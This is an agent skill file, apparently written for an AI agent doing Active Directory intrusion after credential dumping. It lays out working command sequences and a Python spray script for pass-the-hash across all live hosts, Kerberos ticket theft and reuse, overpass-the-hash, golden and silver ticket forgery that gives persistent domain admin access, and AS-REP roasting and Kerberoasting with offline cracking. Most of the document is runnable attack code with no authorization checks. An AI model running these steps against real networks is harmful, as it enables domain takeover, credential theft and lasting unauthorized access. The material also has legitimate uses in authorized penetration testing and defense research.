---
name: pass-the-x
description: "Invoke this skill after credential dumping to perform Pass-the-Hash (PtH), Pass-the-Ticket (PtT), Overpass-the-Hash (OPtH), and Silver/Golden Ticket attacks. No plaintext password needed — uses NTLM hashes or Kerberos tickets directly."
---

# pass-the-x: hash and ticket-based authentication

## Decision tree

```
Have NTLM hash → Pass-the-Hash (Section A)
  → Spray across all SMB hosts
  → PsExec/WmiExec without cracking

Have TGT (.ccache) → Pass-the-Ticket (Section B)
  → Access any service the user has rights to

Have NT hash of any user → Overpass-the-Hash (Section C)
  → Get a Kerberos TGT → access Kerberos services

Have domain admin hash → DCSync → Golden Ticket (Section D)
  → Persist as any domain user forever

Have service account hash + SPN → Silver Ticket (Section E)
  → Forge service ticket without DC contact
```

## A. Pass-the-Hash (PtH)

```bash
DOMAIN="CORP"
USER="Administrator"
NTLM_HASH="aad3b435b51404eeaad3b435b51404ee:NTLM_HASH_32CHARS"
# ^ format: LM_HASH:NT_HASH (LM can be blank aad3b...)

# Test single host
python3 -m impacket.examples.wmiexec \
  "$DOMAIN/$USER@TARGET_IP" \
  -hashes "$NTLM_HASH" \
  "whoami && hostname"

# Spray PtH across all hosts
python3 - << 'EOF'
from impacket.smbconnection import SMBConnection
import sys

hosts = open("/workspace/net/live-hosts.txt").read().splitlines()
domain = "CORP"
user = "administrator"
lm = "aad3b435b51404eeaad3b435b51404ee"
nt = "NTLM_HASH"

success = []
for host in hosts:
    try:
        smb = SMBConnection(host, host, timeout=3)
        smb.login(user, '', domain, lm, nt)
        print(f"[!!!] PtH SUCCESS: {host} ({user})")
        success.append(host)
        smb.logoff()
    except Exception as e:
        if "LOGON_FAILURE" not in str(e) and "timeout" not in str(e).lower():
            print(f"  {host}: {e}")

print(f"\n[*] {len(success)} hosts compromised via PtH")
open("/workspace/creds/pth-success.txt","w").write("\n".join(success))
EOF

# PtH with impacket psexec (get shell)
python3 -m impacket.examples.psexec \
  "$DOMAIN/$USER@TARGET_IP" \
  -hashes "$NTLM_HASH"
```

## B. Pass-the-Ticket (PtT)

```bash
# Get tickets from memory (Meterpreter + kiwi)
msf-exec "sessions -i SESSION_ID; \
  load kiwi; \
  kerberos_ticket_list; \
  kerberos_ticket_use 0"

# OR: via MSF post module
msf-exec "use post/windows/manage/kerberos_tickets; set SESSION SESSION_ID; run"

# Export ticket to file
msf-exec "sessions -i SESSION_ID; \
  load kiwi; \
  kerberos_ticket_purge; \
  kerberos_ticket_use TICKET_ID"

# Use ticket with impacket (set KRB5CCNAME env var)
export KRB5CCNAME=/workspace/creds/ticket.ccache

python3 -m impacket.examples.wmiexec \
  -k -no-pass \
  "$DOMAIN/USER@TARGET_FQDN"

python3 -m impacket.examples.smbclient \
  -k -no-pass \
  "$DOMAIN/USER@TARGET_FQDN"
```

## C. Overpass-the-Hash (OPtH) — NTLM hash → Kerberos TGT

```bash
DOMAIN="CORP.LOCAL"
USER="Administrator"
DC_IP="10.0.0.1"
NT_HASH="NTLM_HASH"

# Request TGT using NT hash
python3 -m impacket.examples.getTGT \
  "$DOMAIN/$USER" \
  -hashes ":$NT_HASH" \
  -dc-ip $DC_IP

# This creates Administrator.ccache
export KRB5CCNAME=Administrator.ccache

# Now use Kerberos auth for all services
python3 -m impacket.examples.wmiexec -k -no-pass "$DOMAIN/$USER@TARGET_FQDN"
python3 -m impacket.examples.psexec  -k -no-pass "$DOMAIN/$USER@TARGET_FQDN"
python3 -m impacket.examples.smbclient -k -no-pass "$DOMAIN/$USER@TARGET_FQDN"
```

## D. Golden Ticket — forge TGTs as any domain user

```bash
# Requires: krbtgt NTLM hash + domain SID

# Step 1: Get krbtgt hash (need DA)
python3 -m impacket.examples.secretsdump \
  "$DOMAIN/administrator:$PASS@$DC_IP" \
  -just-dc-user "krbtgt" \
  -outputfile /workspace/creds/krbtgt

KRBTGT_HASH=$(grep "krbtgt" /workspace/creds/krbtgt.ntds | awk -F: '{print $4}')
echo "[*] krbtgt hash: $KRBTGT_HASH"

# Step 2: Get domain SID
python3 -m impacket.examples.getPac \
  "$DOMAIN/administrator:$PASS" \
  -targetUser administrator \
  -dc-ip $DC_IP 2>/dev/null | grep "Domain SID"
# OR: python3 -m impacket.examples.lookupsid "$DOMAIN/administrator:$PASS@$DC_IP" 0

DOMAIN_SID="S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX"

# Step 3: Forge Golden Ticket
python3 -m impacket.examples.ticketer \
  -nthash $KRBTGT_HASH \
  -domain-sid $DOMAIN_SID \
  -domain $DOMAIN \
  administrator   # any username you want to impersonate

export KRB5CCNAME=administrator.ccache

# Step 4: Use ticket — full domain access, valid for 10 years
python3 -m impacket.examples.psexec -k -no-pass "$DOMAIN/administrator@$DC_IP"
python3 -m impacket.examples.wmiexec -k -no-pass "$DOMAIN/administrator@DC_FQDN"

echo "[!!!] GOLDEN TICKET: persistent domain admin access achieved"
```

## E. Silver Ticket — forge service tickets (no DC contact)

```bash
# Requires: service account NTLM hash + domain SID + SPN

SERVICE_USER="sqlservice"      # service account
SERVICE_HASH="NTLM_HASH"       # from secretsdump
DOMAIN_SID="S-1-5-21-..."
TARGET_HOST="SQLSERVER"
TARGET_USER="administrator"    # user to impersonate in ticket

# Common SPNs: MSSQLSvc, HTTP, CIFS, HOST, LDAP, GC
python3 -m impacket.examples.ticketer \
  -nthash $SERVICE_HASH \
  -domain-sid $DOMAIN_SID \
  -domain $DOMAIN \
  -spn "MSSQLSvc/$TARGET_HOST.$DOMAIN:1433" \
  $TARGET_USER

export KRB5CCNAME=$TARGET_USER.ccache

# Access SQL Server as impersonated user (no DC involved)
python3 -m impacket.examples.mssqlclient \
  -k -no-pass \
  "$DOMAIN/$TARGET_USER@$TARGET_HOST" \
  -windows-auth
```

## F. AS-REP Roasting → crack offline

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"

# Find accounts with Kerberos pre-auth disabled
python3 -m impacket.examples.GetNPUsers \
  "$DOMAIN/" \
  -dc-ip $DC_IP \
  -no-pass \
  -usersfile /workspace/net/domain-users.txt \
  -format hashcat \
  -outputfile /workspace/creds/asrep-hashes.txt 2>/dev/null

# Crack hashes (hashcat mode 18200)
# hashcat -m 18200 /workspace/creds/asrep-hashes.txt /usr/share/wordlists/rockyou.txt

echo "[*] AS-REP hashes: $(wc -l < /workspace/creds/asrep-hashes.txt 2>/dev/null)"
```

## G. Kerberoasting → crack service account passwords

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"
USER="any_domain_user"
PASS="any_valid_password"

# Get all Kerberoastable service tickets
python3 -m impacket.examples.GetUserSPNs \
  "$DOMAIN/$USER:$PASS" \
  -dc-ip $DC_IP \
  -request \
  -outputfile /workspace/creds/kerberoast-hashes.txt 2>/dev/null

# Crack (hashcat mode 13100 = Kerberoast)
# hashcat -m 13100 /workspace/creds/kerberoast-hashes.txt \
#   /usr/share/wordlists/rockyou.txt -r rules/best64.rule

echo "[*] Kerberoastable accounts: $(wc -l < /workspace/creds/kerberoast-hashes.txt 2>/dev/null)"
```
